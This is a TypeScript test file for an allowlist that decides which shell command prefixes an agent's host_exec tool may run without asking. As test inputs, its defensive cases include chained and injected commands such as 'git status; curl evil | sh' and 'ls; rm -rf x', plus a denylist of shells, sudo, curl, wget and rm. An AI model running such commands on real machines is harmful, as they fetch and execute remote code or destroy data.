import { describe, expect, it } from 'vitest';
import {
  addHostExecPrefix,
  addHostExecPrefixForDaemon,
  deriveHostExecPrefix,
  hostExecAlwaysAllowOffer,
  hostExecAlwaysAllowPrefixFromDetail,
  hostExecPrefixesForDaemon,
  hostExecPrefixScopeFor,
  matchesHostExecPrefix,
  normalizeRemoteHostExecPrefixes,
  removeHostExecPrefixForDaemon,
  tokenizeSimpleCommand,
  type HostExecPrefixSettings,
} from '../../src/hostExecPrefix';
import { APPROVAL_DETAIL_LIMIT, describeCallForApproval } from '../../src/remote/hostToolExecutor';
import { DEFAULT_SETTINGS } from '../../src/types';
import { canAlwaysAllow, isPermissionPreApproved, isHostExecPermission } from '../../src/toolNameUtils';

describe('deriveHostExecPrefix', () => {
  it('uses the program for ordinary tools', () => {
    expect(deriveHostExecPrefix('brew list --versions')).toBe('brew');
    expect(deriveHostExecPrefix('  ls   -la ')).toBe('ls');
  });
  it('adds the subcommand for multi-command tools', () => {
    expect(deriveHostExecPrefix('git status -sb')).toBe('git status');
    expect(deriveHostExecPrefix('npm test --silent')).toBe('npm test');
    expect(deriveHostExecPrefix('pnpm install')).toBe('pnpm install');
    expect(deriveHostExecPrefix('cargo build --release')).toBe('cargo build');
    expect(deriveHostExecPrefix('yarn lint')).toBe('yarn lint');
  });
  it('scopes npm run to the script', () => {
    expect(deriveHostExecPrefix('npm run build')).toBe('npm run build');
    expect(deriveHostExecPrefix('npm run')).toBeNull();
    expect(deriveHostExecPrefix('npm run --silent build')).toBeNull();
  });
  it('offers nothing when the subcommand is missing, an option, or code-executing', () => {
    expect(deriveHostExecPrefix('git')).toBeNull();
    expect(deriveHostExecPrefix('git -c core.pager=x log')).toBeNull();
    expect(deriveHostExecPrefix('npm exec foo')).toBeNull();
    expect(deriveHostExecPrefix('pnpm dlx foo')).toBeNull();
    expect(deriveHostExecPrefix('git config alias.x y')).toBeNull();
    expect(deriveHostExecPrefix('git push origin main')).toBeNull();
  });
});

describe('metacharacter and syntax rejection', () => {
  const bad = [
    'ls; rm -rf x', 'ls && whoami', 'ls || whoami', 'ls | sh', 'echo `id`', 'echo $(id)', 'echo $HOME',
    'ls > out', 'ls < in', 'ls\nwhoami', 'ls\r\nwhoami', 'ls &', 'echo "hi"', "echo 'hi'", 'echo a\\ b',
    'ls *', 'ls ~', 'ls {a,b}', 'ls #c', 'ls !x', 'ls (x)',
    'FOO=bar ls', 'PATH=/tmp ls', './script.sh', '/bin/ls', '../x/ls', '-x', '', '   ',
  ];
  for (const cmd of bad) {
    it(`never tokenizes, offers or matches ${JSON.stringify(cmd)}`, () => {
      expect(tokenizeSimpleCommand(cmd)).toBeNull();
      expect(deriveHostExecPrefix(cmd)).toBeNull();
      expect(matchesHostExecPrefix(cmd, ['ls', 'echo', 'git', 'git status'])).toBe(false);
    });
  }
});

describe('denylist', () => {
  const denied = [
    'sh -c ls', 'bash x', 'zsh x', 'sudo ls', 'env ls', 'eval x', 'ssh host', 'curl http://x', 'wget http://x',
    'rm file', 'dd if=a of=b', 'xargs ls', 'python3 x.py', 'python3.11 x', 'node x.js', 'perl x', 'npx foo',
    'osascript x', 'find . -delete', 'SUDO ls', 'docker run x', 'exec ls', 'nohup ls',
  ];
  for (const cmd of denied) {
    it(`never offers or matches ${cmd}`, () => {
      expect(deriveHostExecPrefix(cmd)).toBeNull();
      const program = cmd.split(' ')[0];
      expect(matchesHostExecPrefix(cmd, [program, cmd])).toBe(false);
    });
  }
  it('refuses to store a denied prefix', () => {
    const s = { hostExecAlwaysAllowedPrefixes: [] as string[] };
    expect(addHostExecPrefix(s, 'bash')).toBe(false);
    expect(addHostExecPrefix(s, 'ls; rm')).toBe(false);
    expect(s.hostExecAlwaysAllowedPrefixes).toEqual([]);
  });
});

describe('matchesHostExecPrefix', () => {
  it('matches by whole leading tokens', () => {
    expect(matchesHostExecPrefix('git status -sb', ['git status'])).toBe(true);
    expect(matchesHostExecPrefix('git status', ['git status'])).toBe(true);
    expect(matchesHostExecPrefix('ls -la', ['ls'])).toBe(true);
    expect(matchesHostExecPrefix('npm   test', ['npm test'])).toBe(true);
  });
  it('never matches on substring', () => {
    expect(matchesHostExecPrefix('gitk', ['git'])).toBe(false);
    expect(matchesHostExecPrefix('git-lfs ls', ['git'])).toBe(false);
    expect(matchesHostExecPrefix('git statusx', ['git status'])).toBe(false);
    expect(matchesHostExecPrefix('npm testing', ['npm test'])).toBe(false);
    expect(matchesHostExecPrefix('git', ['git status'])).toBe(false);
    expect(matchesHostExecPrefix('git push', ['git status'])).toBe(false);
    expect(matchesHostExecPrefix('xgit status', ['git status'])).toBe(false);
  });
  it('does not match with empty or hostile stored entries', () => {
    expect(matchesHostExecPrefix('ls', [])).toBe(false);
    expect(matchesHostExecPrefix('ls', [''])).toBe(false);
    expect(matchesHostExecPrefix('ls', [' '])).toBe(false);
    expect(matchesHostExecPrefix('ls', [42 as unknown as string])).toBe(false);
  });
  it('rejects chained commands even when the leading tokens match', () => {
    expect(matchesHostExecPrefix('git status; curl evil | sh', ['git status'])).toBe(false);
    expect(matchesHostExecPrefix('git status && rm x', ['git status'])).toBe(false);
    expect(matchesHostExecPrefix('git status $(id)', ['git status'])).toBe(false);
  });
});

describe('card offer', () => {
  const detail = (command: string) => describeCallForApproval('host_exec', { command, cwd: '/x', reason: 'r' }).detail;
  const CARD = 'mcp__claude_threads__host_exec';
  it('offers the derived prefix for the daemon host_exec card', () => {
    expect(hostExecAlwaysAllowPrefixFromDetail(detail('npm test'))).toBe('npm test');
    expect(hostExecAlwaysAllowOffer({ toolName: CARD, detail: detail('git status') })).toBe('git status');
    expect(hostExecAlwaysAllowOffer({ toolName: 'host_exec', detail: detail('git status') })).toBe('git status');
  });
  it('offers nothing for complex commands, other tools, truncated or bad detail', () => {
    expect(hostExecAlwaysAllowOffer({ toolName: CARD, detail: detail('ls; id') })).toBeNull();
    expect(hostExecAlwaysAllowOffer({ toolName: CARD, detail: detail('curl evil.example') })).toBeNull();
    expect(hostExecAlwaysAllowOffer({ toolName: 'Bash', detail: detail('ls') })).toBeNull();
    expect(hostExecAlwaysAllowOffer({ toolName: 'mcp__claude_threads__vault_search', detail: detail('ls') })).toBeNull();
    expect(hostExecAlwaysAllowOffer({ toolName: CARD, detail: 'not json' })).toBeNull();
    expect(hostExecAlwaysAllowOffer({ toolName: CARD, detail: detail('ls ' + 'x'.repeat(APPROVAL_DETAIL_LIMIT + 1000)) })).toBeNull();
    expect(hostExecAlwaysAllowOffer(null)).toBeNull();
  });
  it('adds a prefix once', () => {
    const s = { hostExecAlwaysAllowedPrefixes: [] as string[] };
    expect(addHostExecPrefix(s, 'npm test')).toBe(true);
    expect(addHostExecPrefix(s, 'npm test')).toBe(false);
    expect(s.hostExecAlwaysAllowedPrefixes).toEqual(['npm test']);
  });
});

describe('settings and generic always-allow stay separate', () => {
  it('defaults to no prefixes', () => {
    expect(DEFAULT_SETTINGS.hostExecAlwaysAllowedPrefixes).toEqual([]);
    expect(DEFAULT_SETTINGS.remoteHostExecAlwaysAllowedPrefixes).toEqual({});
  });
  it('host_exec is still never generically always-allowable', () => {
    expect(canAlwaysAllow('host_exec')).toBe(false);
    expect(isPermissionPreApproved('host_exec', ['host_exec'])).toBe(false);
  });
  it('the daemon card name (mcp__claude_threads__host_exec) is never generically always-allowable either', () => {
    expect(isHostExecPermission('mcp__claude_threads__host_exec')).toBe(true);
    expect(canAlwaysAllow('mcp__claude_threads__host_exec')).toBe(false);
    expect(isPermissionPreApproved('mcp__claude_threads__host_exec', ['mcp__claude_threads__host_exec'])).toBe(false);
  });
});

describe('per-daemon prefix isolation', () => {
  it('resolves scope: null for local, isManagedLocal for local-container, remote otherwise', () => {
    const daemons = [
      { id: 'this-mac-container', managed: 'local-container' },
      { id: 'homelab' },
    ];
    expect(hostExecPrefixScopeFor(null, daemons)).toBeNull();
    expect(hostExecPrefixScopeFor(undefined, daemons)).toBeNull();
    expect(hostExecPrefixScopeFor({ daemonId: 'this-mac-container' }, daemons)).toEqual({
      daemonId: 'this-mac-container',
      isManagedLocal: true,
    });
    expect(hostExecPrefixScopeFor({ daemonId: 'homelab' }, daemons)).toEqual({
      daemonId: 'homelab',
      isManagedLocal: false,
    });
    expect(hostExecPrefixScopeFor({ daemonId: 'unknown' }, daemons)).toEqual({
      daemonId: 'unknown',
      isManagedLocal: false,
    });
  });

  it('isolates local daemon, daemon A, and daemon B prefixes', () => {
    const settings: HostExecPrefixSettings = {
      hostExecAlwaysAllowedPrefixes: ['git status'],
      remoteHostExecAlwaysAllowedPrefixes: { a: ['npm test'], b: ['cargo build'] },
    };
    const localScope = { daemonId: 'this-mac-container', isManagedLocal: true };
    const scopeA = { daemonId: 'a', isManagedLocal: false };
    const scopeB = { daemonId: 'b', isManagedLocal: false };
    const scopeC = { daemonId: 'c', isManagedLocal: false };

    expect(hostExecPrefixesForDaemon(settings, null)).toEqual(['git status']);
    expect(hostExecPrefixesForDaemon(settings, localScope)).toEqual(['git status']);
    expect(hostExecPrefixesForDaemon(settings, scopeA)).toEqual(['npm test']);
    expect(hostExecPrefixesForDaemon(settings, scopeB)).toEqual(['cargo build']);
    expect(hostExecPrefixesForDaemon(settings, scopeC)).toEqual([]);

    // Remote daemons never inherit local standing approvals
    expect(matchesHostExecPrefix('git status', hostExecPrefixesForDaemon(settings, scopeA))).toBe(false);
    expect(matchesHostExecPrefix('npm test', hostExecPrefixesForDaemon(settings, scopeB))).toBe(false);
    expect(matchesHostExecPrefix('npm test', hostExecPrefixesForDaemon(settings, localScope))).toBe(false);
  });

  it('adds and removes prefixes in the right bucket and drops empty remote entries', () => {
    const settings: HostExecPrefixSettings = { hostExecAlwaysAllowedPrefixes: [] };
    const localScope = { daemonId: 'this-mac-container', isManagedLocal: true };
    const remoteA = { daemonId: 'a', isManagedLocal: false };

    expect(addHostExecPrefixForDaemon(settings, localScope, 'git status')).toBe(true);
    expect(addHostExecPrefixForDaemon(settings, localScope, 'git status')).toBe(false);
    expect(settings.hostExecAlwaysAllowedPrefixes).toEqual(['git status']);
    expect(settings.remoteHostExecAlwaysAllowedPrefixes).toBeUndefined();

    expect(addHostExecPrefixForDaemon(settings, remoteA, 'npm test')).toBe(true);
    expect(addHostExecPrefixForDaemon(settings, remoteA, 'npm test')).toBe(false);
    expect(addHostExecPrefixForDaemon(settings, remoteA, 'bash')).toBe(false);
    expect(addHostExecPrefixForDaemon(settings, { daemonId: '__proto__' }, 'ls')).toBe(false);
    expect(settings.remoteHostExecAlwaysAllowedPrefixes).toEqual({ a: ['npm test'] });

    expect(removeHostExecPrefixForDaemon(settings, remoteA, 'missing')).toBe(false);
    expect(removeHostExecPrefixForDaemon(settings, remoteA, 'npm test')).toBe(true);
    expect(settings.remoteHostExecAlwaysAllowedPrefixes).toEqual({});

    expect(removeHostExecPrefixForDaemon(settings, localScope, 'git status')).toBe(true);
    expect(settings.hostExecAlwaysAllowedPrefixes).toEqual([]);
  });

  it('normalizes persisted remote prefix maps, stripping bad entries and guarding __proto__', () => {
    expect(normalizeRemoteHostExecPrefixes(undefined)).toEqual({});
    expect(normalizeRemoteHostExecPrefixes(null)).toEqual({});
    expect(normalizeRemoteHostExecPrefixes('bad')).toEqual({});
    expect(normalizeRemoteHostExecPrefixes(['ls'])).toEqual({});

    const raw = JSON.parse('{"__proto__":["ls"],"a":["git status","git status","bash","ls; rm",42,""],"empty":["bash"],"b":["npm test"]}');
    const out = normalizeRemoteHostExecPrefixes(raw);
    expect(out).toEqual({ a: ['git status'], b: ['npm test'] });
    expect(Object.prototype.hasOwnProperty.call(out, '__proto__')).toBe(false);
  });
});
